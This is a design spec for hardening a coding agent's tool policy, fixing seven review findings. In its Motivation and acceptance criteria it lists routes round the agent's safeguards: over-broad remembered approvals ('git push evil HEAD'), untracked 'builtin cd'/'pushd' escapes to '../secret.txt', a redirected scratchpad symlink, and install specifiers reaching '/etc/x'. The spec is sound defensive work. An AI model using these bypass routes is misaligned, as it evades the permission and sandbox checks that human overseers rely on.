# SPEC: Agent tool policy hardening (2026-12-21 review, F1)

## Summary

Fix the seven MEDIUM findings M1-M7 of the 2026-12-21 whole-repo review that sit in the native agent's tool policy
(`packages/nax-agent`). A remembered approval covers only the exact plain-word command it was given for. A tool call
outside an operation's advertised tool set is refused. A redirected scratchpad directory is refused. Gated Bash tracks
`builtin cd`, `command cd`, `pushd` and keyword-prefixed `cd` and refuses what it cannot model. Install commands
containment-check `..`, `file:`-style specifiers and flag-attached values. The package-manager short flags `-i` and `-g`
no longer refuse ordinary commands such as `grep -i`. A symlink under `.nax/` that resolves to a glob-named path no
longer disables the OS sandbox.

## Motivation

The review (`projects/nax/docs/20261221-review-nax-whole-repo.md` in the maintainer workspace; findings re-verified at
`6129a9dcf`) found these gaps, each confirmed by an adversarial verifier:

- M1: `approvalMemoryKey` (`packages/nax-agent/src/permissions/approval-memory.ts:98-99`) keys a non-package-manager
  command on its first two words. "Allow always" on `git push origin main` therefore also admits `git push evil HEAD`,
  and `rm a.txt` admits `rm a.txt /home/u/.bashrc`. The npm/pnpm/yarn branch already keys on the full plain-word argv.
- M2: `callTool` (`packages/nax-agent/src/tools/runtime.ts:342`) looks the tool up and runs the policy check, but never
  compares the name against the set `advertised()` returned. Under the default unrestricted profile, a read-only
  operation (declares Read/Glob/Grep) still executes a Write, Edit, Delete or GitCommit the model emits.
- M3: `pathsBranch` (`packages/nax-agent/src/tools/policy-paths-branch.ts:378-385`) checks only that the realpath of
  `join(root, confineTo)` is inside the root. A symlink `.nax/scratchpad -> .nax` passes, and `ScratchpadWrite` can then
  write `.nax/features/x/prd.json`, which the owned-write refusals stop for Write/Edit/Delete.
- M4: `cdTargetsFor` (`packages/nax-agent/src/tools/bash-cwd.ts:62`) recognises only a segment whose first word is
  `cd`. `builtin cd ..`, `command cd ..`, `pushd ..` and `then cd ..` leave the checker's directory frame behind the
  shell's, so a later relative path is judged inside the root while it resolves outside it.
- M5: `findPositionalPathConflict` (`packages/nax-agent/src/tools/package-managers.ts:339-364`) skips every `-`-prefixed
  token and `isPathShapedToken` (`:290`) knows only `./`, `../`, `/`, `~`. `npm install ..`, `npm install file:../../x`,
  `pip install --requirement=/etc/x` and `pip install -r../x` escape the containment check.
- M6: `deniedFlag` (`packages/nax-agent/src/tools/exec-guard.ts:136`) matches `-i` and `-g` and any token that starts
  with them, for every command. Gated Bash (`policy-bash.ts:223`, `refuseWords`) and RunCommand
  (`run-command-exec.ts:135`, `runExecBranch`) both refuse `grep -i`, `sed -i`, `ls -i`, `find . -iname x` and
  `rg -g x foo` with a non-escalatable deny, even under an unconditional grant.
- M7: `listNaxEntries` (`packages/nax-agent/src/sandbox/policy-inputs.ts:65-72`) and `nestedDenyPaths`
  (`nested-mandatory-denies.ts:81`) drop glob characters from the entry NAME only. A symlink `.nax/zz -> /tmp/a*b`
  passes, `literal()` in `policy-builder.ts:94-103` then throws `SANDBOX_POLICY_NOT_LITERAL` on the resolved path, and
  every following sandboxed command fails until the link is removed by hand. `git-guards.ts` (`isLiteral`, `:75-77`)
  already filters on the resolved path.

## Design

### Integration

Symbols this feature only reads:

- `compileToolPolicy(grants: readonly ToolGrant[], root: string, options?: ToolPolicyOptions): ToolPolicy` in
  `packages/nax-agent/src/tools/policy.ts:103`. `options.bashApproval` defaults to `"gated"`; the modes are `"raw"`,
  `"gated"`, `"escalate"` (`src/config/bash-approval.ts`).
- `createCodingToolRuntime` (`packages/nax-agent/src/tools/runtime.ts`), `CodingToolRuntime.advertised(declared)` and
  `CodingToolRuntime.callTool(name, input, context?)`; `CodingToolOutcome` has `kind: "ok" | "error" | "denied"`.
- `buildCodingToolSupport` (`packages/nax-agent/src/coding-tools/coding-tool-support.ts`) calls `runtime.advertised(...)`
  at construction (`:331`) and is the only production creator of the runtime.
- `normalizeExec` (`packages/nax-agent/src/tools/package-managers.ts`) returns `{ argv, cwd }` or `{ error }`.
- `runExecBranch` (`packages/nax-agent/src/tools/run-command-exec.ts:118`) runs RunCommand's `argv` form.
- `buildSandboxPolicy(input: SandboxPolicyInput): SandboxPolicy` (`packages/nax-agent/src/sandbox/policy-builder.ts:171`);
  its `literal()` helper stays the fail-closed backstop and keeps throwing `SANDBOX_POLICY_NOT_LITERAL`.
- `realOrRaw` (`#src/internal/realpath`) and `SANDBOX_GLOB_CHARS` (`src/config/schemas-sandbox.ts:15`).

Symbols this feature changes. Each baseline locates the code only; it is never the interface to implement.

- `approvalMemoryKey(request: ApprovalMemoryRequest): string | undefined` (`src/permissions/approval-memory.ts:68`).
  Baseline: returns `` `${tool}:${first} ${second}` `` for a non-package-manager command. Target: same signature; every
  command that is keyed at all returns `` `${tool}:${first} ${plainWords.join(" ")}` `` where `plainWords` is
  `words.slice(1)` cut before the first word that is a shell control operator (`&&`, `||`, `;`, `|`, `&`), then
  filtered to `PLAIN_WORD` words that do not start with `-`. Cutting at the operator keeps a remembered deny on
  `git push` covering `git push && echo done`; a remembered allow never covers it, because `approvalMemoryApplies`
  refuses a command carrying metacharacters. The package-manager refusals
  (`exec`, `x`, `dlx`, `create`, `init`, ...) and every other `undefined` return stay as they are. A single-word command
  still returns `` `${tool}:${first}` ``. The docblock above it (`:64`, "execute tool plus command/subcommand") is updated to say "plain-word argv". `approvalMemoryApplies` is unchanged. Keys are never persisted (the ACP broker
  holds them in a per-session `Map`, the chat ask controller in a `Set`), so nothing on disk is invalidated.
- `CodingToolRuntime.callTool` (`src/tools/runtime.ts:342`). Baseline: `advertisedNames` starts as an empty `Set` and is
  read only to word a denial redirect. Target: `advertisedNames: ReadonlySet<string> | undefined`, `undefined` until
  `advertised()` has run. The verdict from `opts.policy.check(...)` passes through a new exported helper
  `enforceAdvertisedCeiling(verdict: PolicyVerdict, name: string, advertised: ReadonlySet<string> | undefined): PolicyVerdict`
  in `src/tools/runtime-calltool.ts`. It returns the verdict unchanged when `advertised` is `undefined`, when `name` is in
  it, or when the verdict is already a denial (so the policy's own denial and redirect for a declared-but-ungranted tool
  survive). Otherwise, an allowed or `ask` verdict becomes
  `{ allowed: false, reason: "tool \"<name>\" is not available to this operation", breach: false }`, which then takes
  the existing denial path. The check is on `name`, not on the policy identity (`RunCommand` with `argv` checks as `Exec`).
  `runtime.ts` is 587 lines (limit 600): only the field type, one call and the `?? new Set()` at the redirect change there.
- `pathsBranch` (`src/tools/policy-paths-branch.ts:367`). Baseline: `effectiveRoot = realOrRaw(join(ctx.resolvedRoot,
  scope.confineTo))` with an `isInside` check. Target: keep the `isInside` deny first; then, with
  `expected = join(ctx.resolvedRoot, scope.confineTo)`, deny with `breach: true` when `realOrRaw(expected) !== expected`,
  with a reason that includes `"redirected confine directory"`. `ctx.resolvedRoot` is already realpath-resolved and
  `realOrRaw` keeps a missing trailing segment as written, so a real or not-yet-created `.nax/scratchpad` compares equal.
- `cdTargetsFor(segment, cwd, resolvePath): CdTargetResult` (`src/tools/bash-cwd.ts:57`). Baseline: `words[0] !== "cd"`
  returns `not-cd`. Target: resolve the command head first by skipping leading shell keywords (`if`, `then`, `else`,
  `elif`, `do`, `while`, `until`, `{`) and the wrappers `builtin` and `command`; a head of `cd` or `pushd` parses its
  target exactly as `cd` does today, except that a `pushd` target matching `^\+\d+$` (directory-stack rotation) returns a new
  kind `{ kind: "unmodelled"; text: string }`; `-N` and `-n` start with `-` and already return `option-shaped`, which
  takes the same deny. A head of `popd` also returns `unmodelled`. After
  `command`, the options `-v` and `-V` (which never run the command) make the segment `not-cd`; any other option after
  `command` (`-p`, `--`) returns `unmodelled`. `checkPayload` in `src/tools/policy-bash.ts` maps `unmodelled` to the same
  Category A escalatable deny as `option-shaped`, by stacking its case label on `case "option-shaped":` (`checkPayload`
  is at the complexity limit of 20, so no new branch; the reason text of the stacked case may say `option-shaped`, and no AC pins it); `src/tools/policy-bash-raw.ts` acts only on `resolved` and so ignores
  it, keeping raw mode fail-open. The head resolution goes in a small helper so `cdTargetsFor` stays under the
  complexity limit of 20.
- `findPositionalPathConflict` and `isPathShapedToken` (`src/tools/package-managers.ts:339`, `:290`, module-private).
  Target: each argv token yields a candidate value. A `--long=value` token yields `value`; a short flag with an attached
  value (`-r../x`) yields the part after the two-character flag; a token starting with `file:`, `link:`, `portal:` or
  `git+file:` yields the part after the scheme; any other non-flag token yields itself. A bare flag with no value yields
  nothing. Scheme prefixes are matched case-insensitively. A candidate is path-shaped when it is `.` or `..`, or matches today's
  rules. A candidate that starts with `~/` names the home directory and is refused as outside the root (`validateArgv`
  already refuses a whole token with that prefix); a bare `~` or `~1.2.3` is unchanged. The containment check runs on
  `path.resolve(resolvedCwd, candidate)`. The error names the original argv token, not the extracted candidate. The candidate extraction lives in a new leaf file
  `src/tools/package-spec-paths.ts` (`installPathCandidate(token: string): string | undefined`).
- `deniedFlag(argv: readonly string[]): string | undefined` (`src/tools/exec-guard.ts:136`). Target:
  `deniedFlag(argv: readonly string[], opts?: { shortFlags?: boolean }): string | undefined`; with `shortFlags: false`
  the two-character entries of `DENIED_FLAGS` (`-i`, `-g`) are skipped and the long flags are still checked; the default
  is `true`. Both callers pass `shortFlags: hasManagerWord(words)`. `hasManagerWord(words: readonly string[]): boolean`
  is a new leaf export in `src/tools/manager-words.ts`: true when any word, after taking its basename, lower-casing it
  and stripping a `.cmd`, `.exe`, `.ps1` or `.bat` suffix and then a trailing version suffix matching `\d+(\.\d+)*` (so
  `pip3` and `pip3.12` become `pip`), is one of bun, npm, pnpm, yarn, pip, uv, go, cargo (the keys of `MANAGER_TABLE`)
  or one of the launcher aliases `pipx`, `yarnpkg`, `uvx`. The leaf must not import `package-managers.ts` or
  `policy.ts` (the import-cycle baseline is 0), so it holds its own copy of the name list with a comment pointing at
  `MANAGER_TABLE`; a drift-guard test (US-007) checks every `MANAGER_TABLE` key against it.
- `listNaxEntries(root, stateDir)` (`src/sandbox/policy-inputs.ts:65`) and `nestedDenyPaths(root, matches)`
  (`src/sandbox/nested-mandatory-denies.ts:81`). Target: both drop an entry whose realpath (`realOrRaw`) contains a
  `SANDBOX_GLOB_CHARS` character, in addition to the name test. The rule has one definition: a new leaf
  `src/sandbox/literal-path.ts` exports `isLiteralPath(p: string): boolean` (`!SANDBOX_GLOB_CHARS.test(realOrRaw(p))`),
  and `git-guards.ts`'s private `isLiteral` is replaced by it. A dropped `.nax/` entry gets no `projectStateDenies` deny
  (`policy-builder.ts:162-169`); its resolved path is a glob path the OS sandbox cannot deny literally anyway.
  `nestedDenyPaths` covers only paths strictly below the root; the root-level mandatory entries are out of scope.

### Failure Handling

| Input | Behaviour |
|:---|:---|
| A tool call outside the advertised set whose policy verdict is allowed or `ask` | `callTool` returns `kind: "denied"`; the approval resolver is not called; nothing runs. |
| A tool call outside the advertised set whose policy verdict is already a denial | The policy's own denial (and redirect) is returned unchanged. |
| `callTool` on a runtime whose `advertised()` never ran | No ceiling; behaviour as today. |
| A `confineTo` directory that is a symlink | The path check denies with `breach: true`. |
| A `popd`, a `pushd` stack rotation (`+N`, `-N`, `-n`), or a `command` with an option other than `-v`/`-V`, in a gated Bash segment | Escalatable deny (Category A, `breach: false`). Raw mode is unchanged and allows it. |
| An install argument whose candidate value resolves outside the root, or starts with `~/` | `normalizeExec` returns `{ error }` naming the original argv token. |
| A `.nax/` entry, or a nested (below-the-root) mandatory-deny path, that resolves to a glob-named path | The entry is left out of the policy; `buildSandboxPolicy` does not throw for it. |

## Out of Scope

- US-004 only: adding `ScratchpadWrite` to `NAX_OWNED_WRITE_TOOLS` (`packages/nax/src/agents/nax-owned-writes.ts:156`) is not done. With the confine-directory check in place, `ScratchpadWrite` can only write under the real `.nax/scratchpad`, which the owned-path policy already allows; the owned-set change would also require the identical edit in its pinned copy `packages/nax-agent/test/helpers/nax-owned-paths.ts`.
- US-004 only: a developer who symlinks `.nax` or `.nax/scratchpad` on purpose now has the scratchpad tools refused; nax itself never creates such a link.
- US-003 only: an operation that declares the `Exec` marker without `RunCommand` loses RunCommand; no operation in nax declares that combination.
- US-001 only: a remembered deny now covers only its exact plain-word argv, so `reject_always` on `git push` no longer auto-denies `git push --force origin main`; the request is asked instead.
- US-005 only: directory-stack arithmetic (`pushd +N`, `popd +N`, `dirs`) is not modelled; `pushd +N`, `pushd -N`, `pushd -n` and `popd` take the escalatable `unmodelled` deny.
- US-006 only: the `workspace:` protocol is not treated as a path; it is a version range (`workspace:*`, `workspace:^1.0`).
- US-006 only: a bare semver token starting with `~` (`~1.2.3`) is path-shaped today and stays so; only a candidate starting with `~/` is refused.
- US-007 only: `grep -i npm file.txt`, `grep -i go file.txt` and `grep -i uv file.txt` are still refused, because a package-manager word appears in the command.
- US-008 only: a root-level mandatory-deny entry (`.claude/settings*.json`, `.mcp.json`, `.vscode`, `.idea`, a queue-control file) that is itself a symlink to a glob-named path still makes `literal()` throw; a later feature handles it.
- The other review findings (H1, M8-M23) and all LOW findings are handled by later features.

## Stories

Eight stories. The repo is a Bun-workspace monorepo and each story has one `Workdir`. Seven are independent fixes in
`packages/nax-agent`; US-002 updates the ACP broker tests that US-001's key change breaks. The user bundled M1-M7 as one
feature (a hardening bundle, ruled 2026-12-21).

### US-001: A remembered approval covers only its exact plain-word command

Workdir: packages/nax-agent. No dependencies.

Fix review M1 in `approvalMemoryKey`: key every command on its full plain-word argv, not its first two words.

### US-002: The ACP permission broker re-asks a command that differs from the remembered one

Workdir: packages/nax-agent-acp. Depends on US-001.

Update the ACP broker tests that pinned the two-word key, and add the M1 regression cases at the broker level.

### US-003: A tool outside an operation's advertised set is refused

Workdir: packages/nax-agent. No dependencies.

Fix review M2: `callTool` enforces the advertised set once `advertised()` has run, through `enforceAdvertisedCeiling`.

### US-004: A redirected scratchpad directory is refused

Workdir: packages/nax-agent. No dependencies.

Fix review M3 in `pathsBranch`: a `confineTo` directory whose realpath differs from its expected path is denied.

### US-005: Gated Bash tracks `builtin cd`, `command cd`, `pushd` and keyword-prefixed `cd`

Workdir: packages/nax-agent. No dependencies.

Fix review M4 in `cdTargetsFor` and the gated screen's handling of the new `unmodelled` kind.

### US-006: Install commands containment-check `..`, specifier schemes and flag-attached values

Workdir: packages/nax-agent. No dependencies.

Fix review M5 in `findPositionalPathConflict` with `installPathCandidate`.

### US-007: `-i` and `-g` are refused only in package-manager commands

Workdir: packages/nax-agent. No dependencies.

Fix review M6 in `deniedFlag` and both callers, with `hasManagerWord`.

### US-008: A `.nax/` symlink to a glob-named path does not disable the sandbox

Workdir: packages/nax-agent. No dependencies.

Fix review M7 in `listNaxEntries` and `nestedDenyPaths`, with the shared `isLiteralPath`.

### Context Files

**US-001**

- `packages/nax-agent/src/permissions/approval-memory.ts`
- `packages/nax-agent/test/unit/permissions/approval-memory.test.ts` — the `approvalMemoryKey` table; new rows go here

**US-002**

- `packages/nax-agent-acp/src/server/permissions.ts` — `createPermissionBroker`
- `packages/nax-agent-acp/test/unit/server/permissions.test.ts` — the `setup`, `approval` and `select` helpers

**US-003**

- `packages/nax-agent/src/tools/runtime.ts`
- `packages/nax-agent/src/tools/runtime-calltool.ts` — `resolveDenialOutcome`; the new helper goes here
- `packages/nax-agent/src/coding-tools/coding-tool-support.ts` — `buildCodingToolSupport` advertises at construction
- `packages/nax-agent/test/unit/tools/runtime.test.ts` — runtime construction helpers to copy; it is 760 lines, add nothing to it

**US-004**

- `packages/nax-agent/src/tools/policy-paths-branch.ts`
- `packages/nax-agent/src/tools/scratchpad.ts`
- `packages/nax-agent/test/unit/tools/policy-confine-to.test.ts` — existing symlink fixtures; the new cases go here

**US-005**

- `packages/nax-agent/src/tools/bash-cwd.ts`
- `packages/nax-agent/src/tools/policy-bash.ts` — the `cdTargetsFor` switch in `checkPayload`
- `packages/nax-agent/src/tools/policy-bash-raw.ts` — must stay fail-open
- `packages/nax-agent/test/unit/tools/policy-bash.test.ts` — `policyFor` and `check` helpers, the `cd -` case
- `packages/nax-agent/test/unit/tools/policy-bash-raw.test.ts`

**US-006**

- `packages/nax-agent/src/tools/package-managers.ts`
- `packages/nax-agent/test/unit/tools/package-managers.test.ts` — the `base` fixture and the positional-path describe

**US-007**

- `packages/nax-agent/src/tools/exec-guard.ts`
- `packages/nax-agent/src/tools/policy-bash.ts` — `refuseWords`
- `packages/nax-agent/src/tools/run-command-exec.ts` — `runExecBranch`
- `packages/nax-agent/src/tools/package-managers-table.ts` — `MANAGER_TABLE` keys
- `packages/nax-agent/test/unit/tools/run-command-exec-sandbox.test.ts` — the `ctx()` helper and launcher stub that `runExecBranch` needs

**US-008**

- `packages/nax-agent/src/sandbox/policy-inputs.ts`
- `packages/nax-agent/src/sandbox/nested-mandatory-denies.ts`
- `packages/nax-agent/src/sandbox/git-guards.ts` — `isLiteral` moves to the shared leaf
- `packages/nax-agent/src/sandbox/policy-builder.ts` — `literal()` stays the backstop
- `packages/nax-agent/test/unit/sandbox/policy-inputs.test.ts` — the glob-named directory case at `:81`

### Creates

**US-003**

- `packages/nax-agent/test/unit/tools/runtime-advertised-ceiling.test.ts` — the US-003 runtime cases; `runtime.test.ts` is 760 lines.
- `packages/nax-agent/test/unit/coding-tools/coding-tool-support-advertised-ceiling.test.ts` — the US-003 `buildCodingToolSupport` case.

**US-005**

- `packages/nax-agent/test/unit/tools/policy-bash-cwd-frames.test.ts` — the US-005 gated and raw cases; `policy-bash.test.ts` is 550 lines.

**US-006**

- `packages/nax-agent/src/tools/package-spec-paths.ts` — `installPathCandidate`.
- `packages/nax-agent/test/unit/tools/package-spec-paths.test.ts` — `installPathCandidate` cases.
- `packages/nax-agent/test/unit/tools/package-managers-positional-paths.test.ts` — the `normalizeExec` cases; `package-managers.test.ts` is 575 lines.

**US-007**

- `packages/nax-agent/src/tools/manager-words.ts` — `hasManagerWord`.
- `packages/nax-agent/test/unit/tools/manager-words.test.ts` — `hasManagerWord` cases.
- `packages/nax-agent/test/unit/tools/policy-bash-flags.test.ts` — the US-007 gated Bash cases.
- `packages/nax-agent/test/unit/tools/run-command-exec-flags.test.ts` — the US-007 `runExecBranch` cases; copy the `ctx()` helper and the launcher stub from `run-command-exec-sandbox.test.ts` (they are file-local).

**US-008**

- `packages/nax-agent/src/sandbox/literal-path.ts` — `isLiteralPath`.
- `packages/nax-agent/test/unit/sandbox/literal-path.test.ts` — `isLiteralPath` cases.

### Modifies

**US-001**

- `packages/nax-agent/test/unit/permissions/approval-memory.test.ts` — the table row "AC-3: leading whitespace and subcommand" (line 12) expects `approvalMemoryKey({ tool: "Bash", command: "  git push origin main" })` to be `"Bash:git push"`. The key now carries the full plain-word argv. Replacement invariant: the same input returns `"Bash:git push origin main"` (leading whitespace is still ignored).

**US-002**

- `packages/nax-agent-acp/test/unit/server/permissions.test.ts` — "shared memory rejects git push origin --force after rejecting git push origin main" (line 96) expects one ask and both requests denied, because both keyed to `Bash:git push`. The second request now keys to `Bash:git push origin` and is asked. Replacement invariant: with `reject_always`, a second request for the exact `git push origin main` is denied without a second ask, and `git push origin --force` is asked (two asks).
- `packages/nax-agent-acp/test/unit/server/permissions.test.ts` — "reject_always on a subcommand covers that subcommand only" (line 180) expects two asks and `git push --force origin main` auto-denied after rejecting `git push`. Its key is now `Bash:git push origin main`, so it is asked. Replacement invariant: after `reject_always` on `git push`, both `git push --force origin main` and `git status` are asked (three asks), and a repeated `git push` is denied without an ask.
- `packages/nax-agent-acp/test/unit/server/permissions.test.ts` — "a remembered allow never covers a compound command; a remembered reject does" (line 207) expects `git status src` to be covered by `allow_always` on `git status` (four asks, `git status src` not among them). Its key is now `Bash:git status src`. Replacement invariant: the allow half has five asks and `git status src` is among them; the reject half (a remembered reject covers `git push && echo done`) is unchanged.
- `packages/nax-agent-acp/test/unit/server/permissions.test.ts` — "a remembered allow never covers a later flag" (line 228) expects `git push origin feature` to be covered by `allow_always` on `git push origin main` (three asks). Its key is now `Bash:git push origin feature`. Replacement invariant: four asks, and `git push origin feature` is among them; `--force` and `-f` are still asked.

### Seams

- `enforceAdvertisedCeiling` (created by US-003 in `runtime-calltool.ts`) is reached from `buildCodingToolSupport`, which advertises the operation's declared tools at construction and is the only production creator of the runtime. US-003 AC10 enters there.
- `installPathCandidate` (US-006) is reached from `normalizeExec`; US-006's `normalizeExec` ACs enter there.
- `hasManagerWord` (US-007) is reached from gated Bash through `compileToolPolicy(...).check("Bash", ...)` and from RunCommand through `runExecBranch`; US-007's policy and `runExecBranch` ACs enter there.
- `isLiteralPath` (US-008) is reached from `listNaxEntries` and `nestedDenyPaths`; US-008's ACs enter there.

## Acceptance Criteria

### US-001

1. [unit] `approvalMemoryKey({ tool: "Bash", command: "git push origin main" })` returns `"Bash:git push origin main"`.
2. [unit] `approvalMemoryKey({ tool: "Bash", command: "git push evil HEAD" })` returns `"Bash:git push evil HEAD"`.
3. [unit] `approvalMemoryKey({ tool: "Bash", command: "rm a.txt /home/u/.bashrc" })` returns a key that differs from `approvalMemoryKey({ tool: "Bash", command: "rm a.txt" })`, which returns `"Bash:rm a.txt"`.
4. [unit] `approvalMemoryKey({ tool: "Bash", command: "git config core.hooksPath .husky" })` returns a key that differs from `approvalMemoryKey({ tool: "Bash", command: "git config user.name x" })`.
5. [unit] `approvalMemoryKey({ tool: "Bash", command: "  git push origin main" })` returns `"Bash:git push origin main"`.
6. [unit] `approvalMemoryKey({ tool: "Bash", command: "git push --force origin main" })` returns `"Bash:git push origin main"`, and `approvalMemoryApplies` with that request and an allow decision returns `false`.
7. [unit] `approvalMemoryKey({ tool: "Bash", command: "ls" })` returns `"Bash:ls"`.
8. [unit] `approvalMemoryKey({ tool: "Bash", command: "npm test -- --watch" })` returns `"Bash:npm test"`.
9. [unit] `approvalMemoryKey({ tool: "Bash", command: "npm exec prettier" })` returns `undefined`.
10. [unit] `approvalMemoryKey({ tool: "RunCommand", command: "go test ./pkg/a" })` returns `"RunCommand:go test ./pkg/a"`.
11. [unit] `approvalMemoryKey({ tool: "Bash", command: "git push && echo done" })` returns `"Bash:git push"`.

### US-002

1. [unit] With the client answering `allow_always`, after a broker request for Bash `git push origin main`, a second request for Bash `git push evil HEAD` is sent to the client as a new ask.
2. [unit] With the client answering `allow_always`, after a broker request for Bash `git push origin main`, a second request for the same command `git push origin main` is answered `allow` without a second ask.
3. [unit] With the client answering `reject_always`, after a broker request for Bash `git push origin main`, a second request for the same command is answered `deny` without a second ask.
4. [unit] With the client answering `reject_always`, after a broker request for Bash `git push origin main`, a request for Bash `git push origin --force` is sent to the client as a new ask.
5. [unit] With the client answering `allow_always`, after a broker request for Bash `rm a.txt`, a request for Bash `rm a.txt /home/u/.bashrc` is sent to the client as a new ask.
6. [unit] With the client answering `allow_always`, after a broker request for Bash `git status`, a request for Bash `git status src` is sent to the client as a new ask.
7. [unit] With the client answering `reject_always`, after a broker request for Bash `git push`, a request for Bash `git push && echo done` is answered `deny` without a second ask.

### US-003

1. [unit] On a runtime whose policy grants Write unconditionally, after `advertised(["Read", "Glob", "Grep"])`, `callTool("Write", { path: "a.txt", content: "x" })` returns `kind: "denied"` with a reason that includes `is not available to this operation`, and `a.txt` is not created in the root.
2. [unit] On a runtime whose policy grants Delete unconditionally and whose root holds `keep.txt`, after `advertised(["Read"])`, `callTool("Delete", { path: "keep.txt" })` returns `kind: "denied"` and `keep.txt` still exists.
3. [unit] On a runtime whose policy grants Write unconditionally and whose `advertised()` was never called, `callTool("Write", { path: "a.txt", content: "x" })` returns `kind: "ok"` and `a.txt` holds `x`.
4. [unit] On a runtime whose policy grants Write unconditionally, after `advertised(["Read", "Write"])`, `callTool("Write", { path: "a.txt", content: "x" })` returns `kind: "ok"`.
5. [unit] On a runtime whose policy has no Write grant, after `advertised(["Read", "Write"])`, `callTool("Write", ...)` returns `kind: "denied"` with a reason that does not include `is not available to this operation` (the policy's own denial).
6. [unit] On a runtime whose policy grants Write unconditionally with an `ask` rule on Write, and an approval resolver stub, after `advertised(["Read"])`, `callTool("Write", ...)` returns `kind: "denied"` and the resolver stub is never called.
7. [unit] `enforceAdvertisedCeiling` given an allowed verdict, the name `"Write"` and the set `{"Read"}` returns a verdict with `allowed: false` and `breach: false`.
8. [unit] `enforceAdvertisedCeiling` given an allowed verdict, the name `"Write"` and `undefined` returns the same verdict object.
9. [unit] On a runtime whose policy grants GitCommit unconditionally, after `advertised(["Read", "Glob", "Grep"])`, `callTool("GitCommit", { message: "m" })` returns `kind: "denied"`.
10. [unit] A coding tool support built by `buildCodingToolSupport` for an operation that declares only `Read`, `Glob` and `Grep`, with grants that allow Write unconditionally, returns `kind: "denied"` when its runtime's `callTool("Write", { path: "a.txt", content: "x" })` is invoked, and `a.txt` is not created.

### US-004

1. [unit] With `<root>/.nax/scratchpad` a symlink to `<root>/.nax`, `compileToolPolicy` for a root that grants ScratchpadWrite returns, for `check("ScratchpadWrite", scratchpad scope, { path: "features/x/prd.json" })`, a verdict with `allowed: false` and `breach: true` whose reason includes `redirected confine directory`.
2. [unit] With `<root>/.nax/scratchpad` a symlink to `<root>`, the same ScratchpadWrite check for `{ path: "notes.md" }` returns `allowed: false` with `breach: true`.
3. [unit] With `compileToolPolicy` granting ScratchpadRead unconditionally and `<root>/.nax/scratchpad` a symlink to `<root>/.nax`, the ScratchpadRead check for `{ path: "features/x/prd.json" }` returns `allowed: false` with `breach: true`.
4. [unit] With `<root>/.nax/scratchpad` a real directory, the ScratchpadWrite check for `{ path: "notes.md" }` returns `allowed: true`.
5. [unit] With no `<root>/.nax/scratchpad` on disk, the ScratchpadWrite check for `{ path: "notes.md" }` returns `allowed: true`.
6. [unit] With `confineTo` set to `"../outside"`, the ScratchpadWrite check returns `allowed: false` with the existing outside-the-root reason, not `redirected confine directory`.

### US-005

In each AC below the root holds a directory `a`, and the policy is `compileToolPolicy([{ tool: "Bash", patterns: ["*"] }], root)` in its default `gated` mode unless stated.

1. [unit] The Bash check for `cd a && builtin cd .. && cat ../secret.txt` returns `allowed: false`.
2. [unit] The Bash check for `cd a && command cd .. && cat ../secret.txt` returns `allowed: false`.
3. [unit] The Bash check for `cd a && pushd .. && cat ../secret.txt` returns `allowed: false`.
4. [unit] The Bash check for `cd a && if true; then cd ..; fi; cat ../secret.txt` returns `allowed: false`.
5. [unit] The Bash check for `pushd a && cat inner.txt`, with `a/inner.txt` present, returns `allowed: true`.
6. [unit] The Bash check for `builtin cd a && cat inner.txt`, with `a/inner.txt` present, returns `allowed: true`.
7. [unit] The Bash check for `cd a && popd && cat x.txt` returns `allowed: false` with `breach: false` and `escalatable: true`.
8. [unit] With `bashApproval: "raw"`, the Bash check for `pushd .. && ls` returns the same `allowed` value as the raw check for `ls` alone.
9. [unit] `cdTargetsFor` on the segment for `popd`, with `cwd` `[<root>]` and a `resolvePath` that joins against the frame, returns `kind: "unmodelled"`.
10. [unit] `cdTargetsFor` on the segment for `then cd a`, with `cwd` `[<root>]` and a `resolvePath` that joins against the frame, returns `kind: "resolved"` with `targets` equal to `[<root>/a]`.
11. [unit] The Bash check for `cd a && pushd b && pushd +1 && cat ../../x`, with `a/b` present, returns `allowed: false` with `breach: false` and `escalatable: true`.
12. [unit] (guard, passes today) The Bash check for `command -v git` returns `allowed: true`.
13. [unit] `cdTargetsFor` on the segment for `command -p cd a`, with the same `cwd` and `resolvePath`, returns `kind: "unmodelled"`.

### US-006

`base` is the existing `package-managers.test.ts` fixture (repo root `/repo`, package `packages/foo`).

1. [unit] `normalizeExec({ ...base, argv: ["npm", "install", ".."], target: "repoRoot" })` returns an `error` that names `..`.
2. [unit] `normalizeExec({ ...base, argv: ["npm", "install", "file:../../x"], target: "package" })` returns an `error` that names `file:../../x`.
3. [unit] `normalizeExec({ ...base, argv: ["yarn", "add", "link:../../../x"], target: "package" })` returns an `error`.
4. [unit] `normalizeExec({ ...base, argv: ["pip", "install", "--requirement=/etc/x"], target: "package" })` returns an `error`.
5. [unit] `normalizeExec({ ...base, argv: ["pip", "install", "-r../../../x.txt"], target: "package" })` returns an `error`.
6. [unit] `normalizeExec({ ...base, argv: ["pip", "install", "--editable=../../../x"], target: "package" })` returns an `error`.
7. [unit] `normalizeExec({ ...base, argv: ["npm", "install", "file:./vendor/x"], target: "package" })` returns an `argv` and no `error`.
8. [unit] `normalizeExec({ ...base, argv: ["pip", "install", "-r./requirements.txt"], target: "package" })` returns an `argv` and no `error`.
9. [unit] `normalizeExec({ ...base, argv: ["pnpm", "add", "workspace:*"], target: "package" })` returns an `argv` and no `error`.
10. [unit] `installPathCandidate("--requirement=/etc/x")` returns `"/etc/x"`.
11. [unit] `installPathCandidate("-r../x")` returns `"../x"`.
12. [unit] `installPathCandidate("git+file:///etc/x")` returns `"///etc/x"`.
13. [unit] `installPathCandidate("--save-dev")` returns `undefined`.
14. [unit] `installPathCandidate("left-pad")` returns `"left-pad"`.
15. [unit] `normalizeExec({ ...base, argv: ["npm", "install", "file:~/x"], target: "package" })` returns an `error` that names `file:~/x`.
16. [unit] (guard, passes today) `normalizeExec({ ...base, argv: ["npm", "install", "--save-prefix=~", "left-pad"], target: "package" })` returns an `argv` and no `error`.
17. [unit] `installPathCandidate("FILE:../x")` returns `"../x"`.

### US-007

In the Bash ACs the policy is `compileToolPolicy([{ tool: "Bash", patterns: ["*"] }], root)` in its default `gated` mode.

1. [unit] The Bash check for `grep -i foo file.txt` returns `allowed: true`.
2. [unit] The Bash check for `sed -i s/a/b/ file.txt` returns `allowed: true`.
3. [unit] The Bash check for `find . -iname x` returns `allowed: true`.
4. [unit] The Bash check for `rg -g x foo` returns `allowed: true`.
5. [unit] The Bash check for `npm i -g left-pad` returns `allowed: false` with a reason that includes `flag -g is not permitted`.
6. [unit] The Bash check for `env npm i -g left-pad` returns `allowed: false` with a reason that includes `flag -g is not permitted`.
7. [unit] The Bash check for `curl --proxy http://p http://x` returns `allowed: false` with a reason that includes `flag --proxy is not permitted`.
